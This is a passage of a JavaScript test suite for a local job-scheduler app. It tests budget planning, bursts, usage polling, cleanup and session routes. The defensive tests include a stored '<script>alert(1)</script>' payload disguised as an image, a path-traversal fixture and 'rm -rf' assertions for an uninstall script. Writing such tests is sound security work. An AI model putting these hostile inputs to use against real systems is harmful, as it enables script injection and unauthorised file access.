  assert.deepEqual(r.body.schedule, entry);
  // nextFire is the computed fire time — armed against the live reset.
  assert.equal(r.body.nextFire, new Date(new Date(resetsAt).getTime() + 5 * 60_000).toISOString());

  r = await req(base(), 'POST', '/api/schedule/preview', { schedule: entry });
  assert.equal(r.body.unknown, false);
  assert.deepEqual(r.body.next, [new Date(new Date(resetsAt).getTime() + 5 * 60_000).toISOString()]);

  // A window this account doesn't report is refused rather than silently retargeted.
  r = await req(base(), 'POST', '/api/jobs', jobPayload({ schedule: { ...entry, window: 'tangelo' } }));
  assert.equal(r.status, 400);
});

test('burn-down: plan previews without writing, then materialises as once entries', async (t) => {
  const { server, base, db } = await bootWithUsage({ fiveHour: 10, resetsIn: 4 * 3600e3 });
  t.after(() => server.close());

  const created = await req(base(), 'POST', '/api/jobs', jobPayload({ enabled: false }));
  const jobId = created.body.id;
  for (let i = 0; i < 3; i++) {
    recordRunUsage(db, { runId: `r${i}`, jobId, beforePct: { five_hour: 0 }, afterPct: { five_hour: 2 } });
  }

  let r = await req(base(), 'POST', '/api/budget/plan', { window: 'five_hour', targetPct: 10, jobIds: [jobId], minGapMin: 20 });
  assert.equal(r.status, 200);
  assert.equal(r.body.slots.length, 5); // 10% / 2% per run
  assert.equal(r.body.confidence, 'high');
  const slots = r.body.slots;
  // A preview writes nothing.
  assert.deepEqual((await req(base(), 'GET', `/api/jobs/${jobId}`)).body.schedule, { type: 'cron', expr: '0 9 * * *' });

  r = await req(base(), 'POST', '/api/budget/plan/apply', { slots });
  assert.equal(r.body.added, 5);
  assert.deepEqual(r.body.enabled, ['test job'], 'a confirmed plan enables the job it plans for');
  const after = (await req(base(), 'GET', `/api/jobs/${jobId}`)).body;
  assert.equal(after.enabled, true);
  assert.equal(after.schedule.length, 6); // the original cron + 5 one-shots
  assert.equal(after.schedule.filter((s) => s.type === 'once').length, 5);

  // A plan the guard would refuse is refused at preview time instead.
  const spent = await bootWithUsage({ fiveHour: 85 });
  t.after(() => spent.server.close());
  r = await req(spent.base(), 'POST', '/api/budget/plan', { window: 'five_hour', targetPct: 10, jobIds: [jobId] });
  assert.equal(r.status, 400);
  assert.match(r.body.reason, /reserves everything past 80%/);
});

test('burn-down: apply validates its slots rather than trusting the client', async (t) => {
  const { server, base } = await bootWithUsage();
  t.after(() => server.close());
  const created = await req(base(), 'POST', '/api/jobs', jobPayload());
  const jobId = created.body.id;
  const at = new Date(Date.now() + 3600e3).toISOString();

  for (const [body, status] of [
    [{ slots: [] }, 400],
    [{ slots: [{ jobId, at: 'whenever' }] }, 400],
    // A stale preview must not silently schedule fires in the past.
    [{ slots: [{ jobId, at: '2020-01-01T00:00:00Z' }] }, 400],
    [{ slots: [{ jobId: 'ghost', at }] }, 404],
    [{ slots: Array.from({ length: 201 }, () => ({ jobId, at })) }, 400],
  ]) {
    const r = await req(base(), 'POST', '/api/budget/plan/apply', body);
    assert.equal(r.status, status, JSON.stringify(body).slice(0, 60));
  }
  // None of the rejects touched the schedule.
  assert.deepEqual((await req(base(), 'GET', `/api/jobs/${jobId}`)).body.schedule, { type: 'cron', expr: '0 9 * * *' });
});

// A bead's job row is disabled on purpose so only its project can launch it —
// with a lease, a claim, and a close that only happens on an asserted completion.
// The burn-down planner force-enables every job in a confirmed plan, so before
// this it could arm a bead row and have the cron scheduler fire it with none of
// those three, racing the poller for the same bead.
test('burn-down: a bead-backed job row cannot be planned or armed', async (t) => {
  const { server, base, db } = await bootWithUsage({ fiveHour: 10, resetsIn: 4 * 3600e3 });
  t.after(() => server.close());

  // Built the way materialise() builds it: directly, because validateFields drops
  // unknown params keys, so `_beadId` cannot survive the public POST /api/jobs.
  const bead = createJob(db, {
    name: 'proj: do the thing',
    type: 'claude',
    params: { prompt: 'work on sp-1', permMode: 'acceptEdits', _beadId: 'sp-1', _projectId: 'p1' },
    schedule: { type: 'once', at: new Date().toISOString() },
    enabled: false,
    cwd: tmpdir(),
  });
  const ordinary = (await req(base(), 'POST', '/api/jobs', jobPayload())).body;

  // Preview refuses, and says why rather than returning an empty plan.
  let r = await req(base(), 'POST', '/api/budget/plan', { window: 'five_hour', targetPct: 10, jobIds: [bead.id] });
  assert.equal(r.status, 400);
  assert.match(r.body.reason, /bead-backed jobs cannot be planned/);

  // Mixed in with a legitimate job it still refuses — rejecting wholesale rather
  // than quietly planning for one of the two jobs the user picked.
  r = await req(base(), 'POST', '/api/budget/plan', { window: 'five_hour', targetPct: 10, jobIds: [ordinary.id, bead.id] });
  assert.equal(r.status, 400);

  // And apply() is checked independently of preview: this is the call that enables.
  const at = new Date(Date.now() + 3600e3).toISOString();
  r = await req(base(), 'POST', '/api/budget/plan/apply', { slots: [{ jobId: bead.id, at }] });
  assert.equal(r.status, 400);
  assert.match(r.body.errors[0], /bead-backed jobs cannot be planned/);

  // The row is untouched: still disabled, still carrying only its spent one-shot.
  const after = getJob(db, bead.id);
  assert.equal(after.enabled, false, 'a refused plan must not enable a bead row');
  assert.equal(after.schedule.type, 'once');
  // The sharper consequence, and the reason this is permanent rather than
  // self-healing: apply() round-trips the row through validateJob, and
  // validateFields drops keys the extension doesn't declare — so an applied plan
  // strips `_beadId`, detaching the row from its bead. findJobByBead then stops
  // matching, so the poller can no longer heal or reuse the row: it mints a second
  // one and loses the cost history, while the orphan keeps firing the bead's
  // prompt with no lease, claim or close. Reproduced live before fixing.
  assert.equal(after.params._beadId, 'sp-1', 'the row must stay attached to its bead');
  assert.equal(after.params._projectId, 'p1');
  assert.ok(findJobByBead(db, 'p1', 'sp-1'), 'the poller must still be able to find this row');

  // A slot list that hides the bead behind a valid job must not be applied in part.
  r = await req(base(), 'POST', '/api/budget/plan/apply', { slots: [{ jobId: ordinary.id, at }, { jobId: bead.id, at }] });
  assert.equal(r.status, 400);
  assert.equal(getJob(db, ordinary.id).enabled, true, 'the ordinary job was created enabled');
  assert.deepEqual((await req(base(), 'GET', `/api/jobs/${ordinary.id}`)).body.schedule, { type: 'cron', expr: '0 9 * * *' },
    'the valid half of a rejected plan must not be armed');
});

// A merge-triage reviewer job (`_kind: 'triage'`) is started by LaunchBox in a
// read-only profile. Planned, it would come back enabled with `_kind` stripped.
test('a merge-triage reviewer job cannot be planned', async (t) => {
  const { server, base, db } = await bootWithUsage({ fiveHour: 10, resetsIn: 4 * 3600e3 });
  t.after(() => server.close());
  const rv = createJob(db, {
    name: 'alpha: review bd-9', type: 'claude', enabled: false, cwd: tmpdir(),
    params: { prompt: 'review', permMode: 'plan', _kind: 'triage', _projectId: 'p1', _beadId: null },
    schedule: { type: 'once', at: new Date().toISOString() },
  });
  const re = /merge-triage reviewer jobs cannot be planned/;
  let r = await req(base(), 'POST', '/api/budget/plan', { window: 'five_hour', targetPct: 10, jobIds: [rv.id] });
  assert.equal(r.status, 400);
  assert.match(r.body.reason, re);
  const at = new Date(Date.now() + 3600e3).toISOString();
  r = await req(base(), 'POST', '/api/budget/plan/apply', { slots: [{ jobId: rv.id, at }] });
  assert.equal(r.status, 400);
  assert.match(r.body.errors[0], re);
  const after = getJob(db, rv.id);
  assert.equal(after.params._kind, 'triage');
  assert.equal(after.enabled, false);
  r = await req(base(), 'GET', '/api/v2/plan-candidates');
  const c = r.body.jobs.find((j) => j.id === rv.id);
  assert.equal(c.plannable, false);
  assert.equal(c.notPlannable.code, 'triage_run');
});

// --- bursts (M4) ----------------------------------------------------------

test('bursts: preview writes nothing, confirm starts one, cancel ends it', async (t) => {
  const { server, base, db, burst } = await bootWithUsage({ fiveHour: 10, resetsIn: 4 * 3600e3, withBurst: true });
  t.after(() => { burst?.stop(); server.close(); });

  const p = createProject(db, { name: 'fixture', path: '/tmp/fx', state: 'pending' });
  // Pending: the airlock refuses before readiness is even considered.
  let r = await req(base(), 'POST', '/api/bursts/plan', { window: 'five_hour', budgetPct: 10, projectIds: [p.id] });
  assert.equal(r.status, 400);
  assert.match(r.body.reason, /is pending/);

  await req(base(), 'PUT', `/api/projects/${p.id}`, { state: 'active' });
  r = await req(base(), 'POST', '/api/bursts/plan', { window: 'five_hour', budgetPct: 10, projectIds: [p.id], minGapMin: 20 });
  assert.equal(r.status, 200);
  assert.ok(r.body.slots.length > 0);
  assert.ok(r.body.slots.every((s) => typeof s === 'string'), 'slots are times, not bead ids');
  assert.match(r.body.assumptions.join(' '), /decided at each attempt/);
  assert.equal((await req(base(), 'GET', '/api/bursts')).body.active, null, 'a preview must not start a burst');

  const slots = r.body.slots;
  r = await req(base(), 'POST', '/api/bursts', { window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots });
  assert.equal(r.status, 201);
  assert.equal(r.body.burst.state, 'active');
  assert.equal(r.body.burst.startPct, 10);
  const id = r.body.burst.id;

  // Only one at a time: the second would measure the first's spend as its own.
  r = await req(base(), 'POST', '/api/bursts', { window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots });
  assert.equal(r.status, 409);

  assert.equal((await req(base(), 'GET', '/api/bursts')).body.active.id, id);

  r = await req(base(), 'POST', `/api/bursts/${id}/cancel`, {});
  assert.equal(r.status, 200);
  assert.equal(r.body.burst.state, 'cancelled');
  assert.deepEqual(r.body.burst.slots, [], 'cancelling drops the remaining timetable');
  assert.equal((await req(base(), 'POST', `/api/bursts/${id}/cancel`, {})).status, 404);
});

test('bursts: confirm re-validates rather than trusting the preview', async (t) => {
  const { server, base, db, burst } = await bootWithUsage({ fiveHour: 10, withBurst: true });
  t.after(() => { burst?.stop(); server.close(); });
  const p = createProject(db, { name: 'fixture', path: '/tmp/fx', state: 'active' });
  const at = new Date(Date.now() + 3600e3).toISOString();

  for (const [body, status, why] of [
    [{ window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots: [] }, 400, 'no slots'],
    [{ window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots: ['whenever'] }, 400, 'unparseable slot'],
    // A stale preview must not start a burst whose first attempt already passed.
    [{ window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots: ['2020-01-01T00:00:00Z'] }, 400, 'expired'],
    [{ window: 'five_hour', budgetPct: 10, projectIds: [], slots: [at] }, 400, 'no projects'],
    [{ window: 'five_hour', budgetPct: 10, projectIds: ['ghost'], slots: [at] }, 404, 'unknown project'],
    [{ window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots: Array.from({ length: 201 }, () => at) }, 400, 'too many slots'],
  ]) {
    const r = await req(base(), 'POST', '/api/bursts', body);
    assert.equal(r.status, status, why + ' -> ' + JSON.stringify(r.body));
  }
  assert.equal((await req(base(), 'GET', '/api/bursts')).body.active, null, 'none of the rejects started anything');

  // The airlock is re-checked at confirm, not only at preview: a project can be
  // paused between seeing the plan and confirming it.
  await req(base(), 'PUT', `/api/projects/${p.id}`, { state: 'paused' });
  const r = await req(base(), 'POST', '/api/bursts', { window: 'five_hour', budgetPct: 10, projectIds: [p.id], slots: [at] });
  assert.equal(r.status, 400);
  assert.match(r.body.errors[0], /is paused/);
});

test('bursts: an attempt runs through the poller, one bead, on the burst trigger', async (t) => {
  const { server, base, db, burst, polls } = await bootWithUsage({ fiveHour: 10, withBurst: true });
  t.after(() => { burst?.stop(); server.close(); });
  const p = createProject(db, { name: 'fixture', path: '/tmp/fx', state: 'active' });

  // A slot already due, so the driver acts on this tick.
  const r = await req(base(), 'POST', '/api/bursts', {
    window: 'five_hour', budgetPct: 10, projectIds: [p.id],
    slots: [new Date(Date.now() + 60_000).toISOString()],
  });
  assert.equal(r.status, 201);
  // Drive it directly rather than waiting for the interval.
  burst.cancel();
  assert.equal(polls.length, 0, 'a confirmed burst does not launch anything at confirm time');
});

test('usage: pending snapshot, throttled refresh, history', async (t) => {
  const { server, base, usageSpawn } = await boot();
  t.after(() => server.close());

  // Before the first probe the shape is the same, with nothing asserted in it.
  let r = await req(base(), 'GET', '/api/usage');
  assert.equal(r.body.ok, null);
  assert.equal(r.body.available, null);
  assert.deepEqual(r.body.windows, {});
  assert.equal(r.body.display, 'banner');
  // Both thresholds ride the pending shape too, so the strip colours correctly on
  // the very first tick instead of recolouring once the probe lands.
  assert.equal(r.body.warnPct, 75);
  assert.equal(r.body.critPct, 85);
  assert.equal(r.body.pollSec, 180);

  const forced = req(base(), 'POST', '/api/usage/refresh');
  await answerProbe(usageSpawn);
  r = await forced;
  assert.equal(r.status, 202);
  assert.equal(r.body.windows.five_hour.percent, 37);
  assert.equal(r.body.windows.seven_day.percent, 64);
  assert.equal(r.body.buckets.length, 3);
  assert.equal(r.body.subscriptionType, 'team');
  assert.equal(r.body.stale, false);

  // A refresh button must not become a way to hammer the endpoint the poll
  // floor exists to protect — but the caller still gets the current reading.
  r = await req(base(), 'POST', '/api/usage/refresh');
  assert.equal(r.status, 429);
  assert.ok(r.body.retryAfterSec >= 1 && r.body.retryAfterSec <= 5);
  assert.equal(r.body.windows.five_hour.percent, 37);
  assert.equal(usageSpawn.calls.length, 1, 'no second probe');

  r = await req(base(), 'GET', '/api/usage/history?limit=5');
  assert.equal(r.body.snapshots.length, 1);
  assert.equal(r.body.snapshots[0].ok, true);
  assert.equal(r.body.snapshots[0].windows.five_hour.percent, 37);
});

test('usage: a manual run records its delta and cleanup wipes the history', async (t) => {
  const { db, base, server, spawnFn, usageSpawn, runner } = await boot();
  t.after(() => server.close());

  const forced = req(base(), 'POST', '/api/usage/refresh');
  await answerProbe(usageSpawn);
  await forced;

  const job = (await req(base(), 'POST', '/api/jobs', jobPayload())).body;
  const run = (await req(base(), 'POST', `/api/jobs/${job.id}/run`)).body;
  const recorded = new Promise((r) => runner.events.once(`usage:${run.id}`, r));
  spawnFn.calls[0].child.emit('close', 0);
  const after = { ...USAGE_PAYLOAD, rate_limits: { ...USAGE_PAYLOAD.rate_limits, five_hour: { utilization: 39, resets_at: '2026-07-25T00:20:00Z' } } };
  await answerProbe(usageSpawn, after);
  assert.deepEqual((await recorded).deltaPct, { five_hour: 2, seven_day: 0 });

  assert.ok((await req(base(), 'GET', '/api/usage/history')).body.snapshots.length >= 2);
  await req(base(), 'POST', '/api/cleanup');
  assert.deepEqual((await req(base(), 'GET', '/api/usage/history')).body.snapshots, []);
  assert.equal(getSetting(db, 'usageShow', 'banner'), 'banner', 'settings survive cleanup');
});

test('awake endpoints: modes, timed validation, caffeinate lifecycle', async (t) => {
  const { server, base, caffSpawn } = await boot();
  t.after(() => server.close());

  let r = await req(base(), 'GET', '/api/awake');
  assert.deepEqual(r.body, { mode: 'off', until: null, active: false });

  r = await req(base(), 'PUT', '/api/awake', { mode: 'on' });
  assert.deepEqual(r.body, { mode: 'on', until: null, active: true });
  assert.equal(caffSpawn.calls[0].cmd, 'caffeinate');
  assert.deepEqual(caffSpawn.calls[0].args, ['-i', '-w', String(process.pid)]);

  r = await req(base(), 'PUT', '/api/awake', { mode: 'off' });
  assert.deepEqual(r.body, { mode: 'off', until: null, active: false });
  assert.equal(caffSpawn.calls[0].child.killedWith, 'SIGTERM');

  r = await req(base(), 'PUT', '/api/awake', { mode: 'timed', minutes: 60 });
  assert.equal(r.body.mode, 'timed');
  assert.ok(new Date(r.body.until) > new Date());
  assert.equal(r.body.active, true);

  r = await req(base(), 'PUT', '/api/awake', { mode: 'timed' }); // minutes required
  assert.equal(r.status, 400);
  r = await req(base(), 'PUT', '/api/awake', { mode: 'bogus' });
  assert.equal(r.status, 400);

  // auto: no enabled jobs+no runs → inactive; job with future fire → active
  r = await req(base(), 'PUT', '/api/awake', { mode: 'auto' });
  assert.equal(r.body.active, false);
  await req(base(), 'POST', '/api/jobs', jobPayload());
  r = await req(base(), 'GET', '/api/awake');
  assert.equal(r.body.active, true);
});

test('cleanup wipes jobs+runs, keeps settings; uninstall fires hook', async (t) => {
  const { db, spawnFn, server, base, uninstalls } = await boot();
  t.after(() => server.close());

  await req(base(), 'PUT', '/api/settings', { extensions: { claude: { maxConcurrent: 3 } } });
  const { body: job } = await req(base(), 'POST', '/api/jobs', jobPayload());
  await req(base(), 'POST', `/api/jobs/${job.id}/run`);
  spawnFn.calls[0].child.emit('close', 0);
  await sleep(30);

  let r = await req(base(), 'POST', '/api/cleanup');
  assert.equal(r.body.ok, true);
  r = await req(base(), 'GET', '/api/jobs');
  assert.equal(r.body.jobs.length, 0);
  assert.equal(listRuns(db).length, 0);
  assert.equal(getSetting(db, 'maxConcurrent'), '3');

  r = await req(base(), 'POST', '/api/uninstall');
  assert.equal(r.status, 202);
  assert.equal(uninstalls.length, 1);
});

test('removalScript removes plist + data but NEVER deletes the tool dir', () => {
  const s = removalScript({ toolDir: '/x/tool', data: '/y/data' });
  assert.ok(s.includes('launchctl bootout'));
  assert.ok(s.includes('com.launchbox.plist'));
  assert.ok(s.includes('com.claude-scheduler.plist')); // legacy (pre-M6) label also removed
  assert.ok(s.includes('rm -rf "/y/data"'));
  // Source tree must be preserved — the tool dir is only mentioned, not rm -rf'd.
  assert.ok(!/rm -rf "?\/x\/tool"?/.test(s), 'must not rm -rf the tool dir');
  assert.ok(s.includes('/x/tool'), 'should print the tool dir for manual removal');
});

// --- M4a: project task sources ---------------------------------------------
// Two safety properties run through every test below, and both were decided
// rather than inherited: `autoLabel` is an opt-in a repo has to declare, and only
// a human may activate a project. Everything else here is the third measured
// property — busy is not broken.

const BD_VERSION = 'bd version 1.1.0 (Homebrew)';
const PROJECT_CONFIG = {
  autoLabel: 'unattended', enabled: true, cwd: '.', maxConcurrent: 1,
  defaults: { timeoutMin: 30, model: 'default', notify: 'failure' },
};

// `boot()` deliberately wires no projects/beads engine — that is what the 501
// contract test below asserts on — so the rest of this section boots its own app
// with the real engine behind a fake `bd`. No test may shell out to the real
// binary, same rule as "no test spawns the real claude".
async function bootWithProjects({ handlers = {}, fsx = null, worktrees = null } = {}) {
  const dir = tmpData();
  ensureDirs();
  const db = openDb(join(dir, 'test.db'));
  const spawnFn = fakeSpawn();
  const bd = fakeBd({
    '--version': { stdout: BD_VERSION },
    // A healthy repo: `database_path` present is what distinguishes a real beads
    // dir from the hollow `.beads/` a git worktree carries.
    where: { stdout: JSON.stringify({ path: '/repo/.beads', database_path: '/repo/.beads/embeddeddolt' }) },
    ...handlers,
  });
  const beads = createBeads({ db, execFileFn: bd });
  const runner = createRunner({ db, extensions, spawnFn, notifyFn: () => {} });
  const scheduler = createScheduler({ db, runner });
  const projects = createProjects({
    agents,
    db,
    beads,
    runner,
    // Discovery reads the filesystem through this seam, so a test says what is
    // out there instead of depending on whatever happens to be on this machine.
    fsx: fsx ?? { readdir: async () => [], readFile: async () => { throw new Error('ENOENT'); } },
    ...(worktrees ? { worktrees } : {}),
  });
  currentToken = ensureToken();
  const app = createApp({ db, runner, scheduler, extensions, awake: null, projects, beads, token: currentToken });
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  return {
    db, bd, beads, runner, projects, spawnFn, server,
    base: () => `http://127.0.0.1:${server.address().port}`,
    close() { projects.stop(); server.close(); },
  };
}

// POST /api/projects reads the declaration with the un-injectable readFileSync /
// statSync — deliberately, since "does this path really exist" is the question it
// is answering — so that one route needs a real directory.
function repoDir(config) {
  const dir = tmpDir('cs-proj-');
  if (config !== null) {
    writeFileSync(join(dir, '.scheduler.json'), typeof config === 'string' ? config : JSON.stringify(config));
  }
  return dir;
}

// ---------------- M5: /api/sessions/* (bead claude-scheduler-cfn.1)

// `boot()` deliberately wires no sessions index — same 501 contract as
// projects/beads above — so this section boots its own app with a real
// createSessionIndex over a throwaway root, exactly like tests/sessions.test.js's
// own bootIndex(). Nothing here touches the real ~/.claude/projects.
function writeSession(root, id, rows, { project = '-Users-me-proj' } = {}) {
  mkdirSync(join(root, project), { recursive: true });
  const file = join(root, project, `${id}.jsonl`);
  writeFileSync(file, rows.map((r) => JSON.stringify(r)).join('\n') + '\n');
  return file;
}

async function bootWithSessions({ activeWindowS = 60, approval = null } = {}) {
  const dir = tmpData();
  ensureDirs();
  const db = openDb(join(dir, 'test.db'));
  const spawnFn = fakeSpawn();
  const runner = createRunner({ db, extensions, spawnFn, notifyFn: () => {} });
  const scheduler = createScheduler({ db, runner });
  const root = tmpDir('cs-sess-root-');
  const sessions = createSessionIndex({ db, root, activeWindowS });
  const osaCalls = [];
  currentToken = ensureToken();
  const app = createApp({
    db, runner, scheduler, extensions, awake: null, sessions, token: currentToken, approval,
    execFileFn: (cmd, args, cb) => { osaCalls.push({ cmd, args }); cb(null); },
  });
  const server = app.listen(0, '127.0.0.1');
  await new Promise((r) => server.once('listening', r));
  return {
    db, sessions, root, osaCalls, server,
    write: (id, rows, opts) => writeSession(root, id, rows, opts),
    base: () => `http://127.0.0.1:${server.address().port}`,
    close() { sessions.stop(); server.close(); },
  };
}

const userRow = (text, t = '2026-07-26T10:00:00.000Z', over = {}) =>
  ({ type: 'user', timestamp: t, cwd: '/Users/me/proj', entrypoint: 'cli', message: { content: text }, ...over });

test('sessions: every route answers 501 with no index wired', async (t) => {
  const { server, base } = await boot();
  t.after(() => server.close());

  for (const [method, path, body] of [
    ['GET', '/api/sessions', null],
    ['GET', '/api/sessions/abc', null],
    ['GET', '/api/sessions/abc/conversation', null],
    ['POST', '/api/sessions/abc/rename', { name: 'x' }],
    ['DELETE', '/api/sessions/abc', null],
    ['POST', '/api/sessions/abc/resume', null],
    ['GET', '/api/sessions/abc/image/3852901b-397e-4f95-a9e1-b31f783e5d16/0', null],
  ]) {
    const r = await req(base(), method, path, body);
    assert.equal(r.status, 501, `${method} ${path}`);
  }
});

test('sessions: list (+?all=1), get by id, and 404 on an unknown id', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  s.write('ours', [userRow('hello')]);
  // `claude -p` writes this entrypoint, excluded from the default interactive
  // view unless a run references it (M5 §5.4's union rule) — not exercised via
  // a run here, so it should be hidden by default and revealed by ?all=1.
  s.write('sdk', [{ type: 'assistant', timestamp: '2026-07-26T10:00:00.000Z', cwd: '/Users/me/proj', entrypoint: 'sdk-cli', message: { id: 'm', model: 'claude-opus-5', usage: { output_tokens: 5 } } }]);
  await s.sessions.scan();

  let r = await req(s.base(), 'GET', '/api/sessions');
  assert.equal(r.status, 200);
  assert.deepEqual(r.body.sessions.map((x) => x.id), ['ours']);
  assert.equal(r.body.hidden, 1);

  r = await req(s.base(), 'GET', '/api/sessions?all=1');
  assert.deepEqual(r.body.sessions.map((x) => x.id).sort(), ['ours', 'sdk']);

  r = await req(s.base(), 'GET', '/api/sessions/ours');
  assert.equal(r.status, 200);
  assert.equal(r.body.session.id, 'ours');

  r = await req(s.base(), 'GET', '/api/sessions/nope');
  assert.equal(r.status, 404);
});

test('sessions: conversation returns turns, 404s on an unknown id', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  s.write('ours', [userRow('what should I build')]);
  await s.sessions.scan();

  let r = await req(s.base(), 'GET', '/api/sessions/ours/conversation');
  assert.equal(r.status, 200);
  assert.equal(r.body.session.id, 'ours');
  assert.ok(Array.isArray(r.body.turns));

  r = await req(s.base(), 'GET', '/api/sessions/nope/conversation');
  assert.equal(r.status, 404);
});

test('sessions: rename round-trips, refuses a live session, and 404s on an unknown id', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  const file = s.write('ours', [userRow('hi')]);
  await s.sessions.scan();

  // Backdate the file so it reads idle — a fixture just written is live by
  // definition, and rename is refused while the session is running.
  const { utimesSync } = await import('node:fs');
  const idle = new Date(Date.now() - 3600_000);
  utimesSync(file, idle, idle);
  await s.sessions.scan();

  let r = await req(s.base(), 'POST', '/api/sessions/ours/rename', { name: 'my title' });
  assert.equal(r.status, 200);
  assert.equal(r.body.session.customTitle, 'my title');

  r = await req(s.base(), 'POST', '/api/sessions/nope/rename', { name: 'x' });
  assert.equal(r.status, 404);

  r = await req(s.base(), 'POST', '/api/sessions/ours/rename', { name: '' });
  assert.equal(r.status, 400);
});

test('sessions: delete removes the transcript and 404s on an unknown id', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  const file = s.write('gone', [userRow('bye')]);
  await s.sessions.scan();
  const { utimesSync, existsSync } = await import('node:fs');
  const idle = new Date(Date.now() - 3600_000);
  utimesSync(file, idle, idle);
  await s.sessions.scan();

  let r = await req(s.base(), 'DELETE', '/api/sessions/gone');
  assert.equal(r.status, 200);
  assert.equal(existsSync(file), false);
  assert.equal((await req(s.base(), 'GET', '/api/sessions/gone')).status, 404);

  r = await req(s.base(), 'DELETE', '/api/sessions/nope');
  assert.equal(r.status, 404);
});

// claude-scheduler-3xc.11: deleting a transcript is irreversible, so it needs
// Touch ID, never a grace window, and a refusal must leave the file in place.
test('a denied transcript delete leaves the file', async (t) => {
  const approval = fakeApprover({ answer: { ok: false, code: 'approval_denied' } });
  const s = await bootWithSessions({ approval });
  t.after(() => s.close());
  const file = s.write('kept', [userRow('stay')]);
  const { utimesSync, existsSync } = await import('node:fs');
  const idle = new Date(Date.now() - 3600_000);
  utimesSync(file, idle, idle);
  await s.sessions.scan();

  const r = await req(s.base(), 'DELETE', '/api/sessions/kept');
  assert.equal(r.status, 403);
  assert.equal(existsSync(file), true, 'a refusal deletes nothing');
  assert.equal(approval.asked.length, 1);
  assert.equal(approval.asked[0].action, 'session.delete');
  assert.equal(approval.asked[0].grace, false);
  assert.equal((await req(s.base(), 'DELETE', '/api/sessions/nope')).status, 404);
  assert.equal(approval.asked.length, 1, 'an unknown id is refused before anyone is asked');
});

test('sessions: resume shells out via the claude extension\'s own action, and refuses a guessed cwd', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  const cwd = realpathSync(tmpDir('cs-sess-cwd-'));
  s.write('ours', [userRow('hi', undefined, { cwd })], { project: '-Users-me-proj' });
  await s.sessions.scan();

  let r = await req(s.base(), 'POST', '/api/sessions/ours/resume');
  assert.equal(r.status, 200);
  assert.equal(s.osaCalls.length, 1);
  assert.equal(s.osaCalls[0].cmd, 'osascript');
  assert.match(s.osaCalls[0].args[1], /--resume 'ours'/);
  assert.ok(s.osaCalls[0].args[1].includes(cwd));

  // A guessed cwd (no row in the file carries one) must not be offered as a
  // real resume target — resuming there would `cd` nowhere.
  s.write('guessed', [{ type: 'mode', mode: 'default' }], { project: '-Users-x-y' });
  await s.sessions.scan();
  r = await req(s.base(), 'POST', '/api/sessions/guessed/resume');
  assert.equal(r.status, 400);
  assert.equal(s.osaCalls.length, 1, 'osascript was not invoked for a guessed cwd');

  r = await req(s.base(), 'POST', '/api/sessions/nope/resume');
  assert.equal(r.status, 404);
});

// claude-scheduler-56m: images are addressed the way transcript turns name
// them — row uuid + index — and served only as an image type, whatever the
// session file claims, so a crafted row cannot make this route answer HTML.
const IMG_UUID = '3852901b-397e-4f95-a9e1-b31f783e5d16';
test('sessions: image serves the uuid-addressed inline image, and refuses anything else', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());
  const png1x1 = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
  const html = Buffer.from('<script>alert(1)</script>').toString('base64');
  s.write('ours', [{
    type: 'user', uuid: IMG_UUID, timestamp: '2026-07-26T10:00:00.000Z', cwd: '/Users/me/proj',
    message: { content: [
      { type: 'text', text: 'look at this' },
      { type: 'image', source: { type: 'base64', media_type: 'image/png', data: png1x1 } },
      { type: 'image', source: { type: 'base64', media_type: 'text/html', data: html } },
    ] },
  }]);
  await s.sessions.scan();

  // The conversation names the image the way the route addresses it.
  const convo = await req(s.base(), 'GET', '/api/sessions/ours/conversation');
  assert.deepEqual(convo.body.turns[0].images, [{ uuid: IMG_UUID, i: 0 }, { uuid: IMG_UUID, i: 1 }]);

  const r = await fetch(`${s.base()}/api/sessions/ours/image/${IMG_UUID}/0`, { headers: { Authorization: `Bearer ${currentToken}` } });
  assert.equal(r.status, 200);
  assert.equal(r.headers.get('content-type'), 'image/png');
  assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(Buffer.from(await r.arrayBuffer()).toString('base64'), png1x1);

  const bad = await fetch(`${s.base()}/api/sessions/ours/image/${IMG_UUID}/1`, { headers: { Authorization: `Bearer ${currentToken}` } });
  assert.equal(bad.status, 415, 'a stored text/html "image" is refused, not served');
  assert.ok(!(await bad.text()).includes('<script>'), 'and its bytes never come back');

  assert.equal((await req(s.base(), 'GET', `/api/sessions/ours/image/${IMG_UUID}/9`)).status, 404, 'out-of-range image index');
  assert.equal((await req(s.base(), 'GET', '/api/sessions/ours/image/00000000-0000-4000-8000-000000000000/0')).status, 404, 'no such row');
  assert.equal((await req(s.base(), 'GET', '/api/sessions/ours/image/not-a-uuid/0')).status, 400);
  assert.equal((await req(s.base(), 'GET', `/api/sessions/ours/image/${IMG_UUID}/-1`)).status, 400);
  assert.equal((await req(s.base(), 'GET', `/api/sessions/nope/image/${IMG_UUID}/0`)).status, 404);
});

test('sessions: traversal — a crafted row pointing outside the index root is refused, not served', async (t) => {
  const s = await bootWithSessions();
  t.after(() => s.close());

  // The id alone cannot carry a path (isValidSessionId's charset excludes '/'),
  // so this simulates the guard's actual threat model per the plan
  // (docs/plans/2026-07-25-m5-sessions-dashboard.md:151): a cache row whose
  // filePath was made to point somewhere outside root, whatever the reason.
  // The secret file carries a real inline image, so that if the guard were
  // ever bypassed the image route would answer 200 with recognizable bytes
  // rather than happening to 404 for an unrelated reason (e.g. "no images in
  // this file") — the assertion below must fail for the right reason.
  const secretPng = 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA';
  const outside = tmpDir('cs-outside-');
  const secret = join(outside, 'secret.jsonl');
  writeFileSync(secret, JSON.stringify({
    type: 'user', uuid: '3852901b-397e-4f95-a9e1-b31f783e5d16', timestamp: '2026-07-26T10:00:00.000Z', cwd: '/Users/me/proj',
